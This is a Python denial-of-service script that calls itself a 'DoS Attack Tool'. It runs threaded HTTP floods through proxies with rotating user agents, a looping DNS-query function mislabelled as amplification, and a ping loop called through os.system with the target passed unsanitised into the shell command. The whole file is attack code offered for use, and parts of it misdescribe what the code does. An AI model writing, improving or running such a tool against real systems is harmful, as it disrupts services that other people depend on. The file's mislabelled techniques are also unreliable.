#!/usr/bin/env python3
import threading
import requests
import dns.resolver
import os
import time
import random
import argparse
from urllib3.util.retry import Retry
from requests.adapters import HTTPAdapter
from fake_useragent import UserAgent

# Command line arguments
parser = argparse.ArgumentParser(description='DoS Attack Tool')
parser.add_argument('target', help='Target URL (e.g., https://example.com)')
parser.add_argument('--threads', type=int, default=10, help='Number of attack threads')
parser.add_argument('--duration', type=int, default=3600, help='Attack duration in seconds')
parser.add_argument('--proxy-file', default='proxies.txt', help='File containing proxy list')
args = parser.parse_args()

# Global variables
TARGET = args.target
PROXY_LIST = []
USER_AGENTS = []

# Load proxies from file
def load_proxies(filename):
    try:
        with open(filename, 'r') as f:
            return [line.strip() for line in f.readlines()]
    except FileNotFoundError:
        return ["localhost:8080"]  # Default proxy

# Generate random user agents
def generate_user_agents(count=100):
    ua = UserAgent()
    return [ua.random for _ in range(count)]

# Initialize components
PROXY_LIST = load_proxies(args.proxy_file)
USER_AGENTS = generate_user_agents()

def get_random_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "*/*",
        "Connection": "keep-alive",
        "Cache-Control": "no-cache",
        "Pragma": "no-cache"
    }

def http_attack(url, count=1000):
    session = requests.Session()
    retries = Retry(total=3, backoff_factor=0.1)
    adapter = HTTPAdapter(max_retries=retries)
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    
    for _ in range(count):
        try:
            session.get(url, headers=get_random_headers(),
                        proxies={"http": random.choice(PROXY_LIST)},
                        timeout=2)
        except:
            pass

def dns_amplify(domain):
    resolver = dns.resolver.Resolver()
    resolver.nameservers = ["8.8.8.8", "1.1.1.1"]
    
    while True:
        try:
            resolver.resolve(domain, "A")
        except:
            pass

def icmp_flood(target):
    while True:
        try:
            os.system(f"ping -c 1 {target} > /dev/null 2>&1")
        except:
            pass

if __name__ == "__main__":
    print(f"Starting DoS attack on {TARGET}...")
    print(f"Duration: {args.duration} seconds")
    print(f"Threads: {args.threads}")
    
    # Start attack threads
    threads = []
    for _ in range(args.threads):
        threads.append(threading.Thread(target=http_attack, args=(TARGET,)))
    
    # Add DNS amplification
    threads.append(threading.Thread(target=dns_amplify, args=(TARGET.split('//')[1],)))
    
    # Add ICMP flood
    threads.append(threading.Thread(target=icmp_flood, args=(TARGET.split('//')[1],)))
    
    # Start all threads
    for t in threads:
        t.daemon = True
        t.start()
    
    # Keep program running
    try:
        start_time = time.time()
        while time.time() - start_time < args.duration:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nAttack stopped")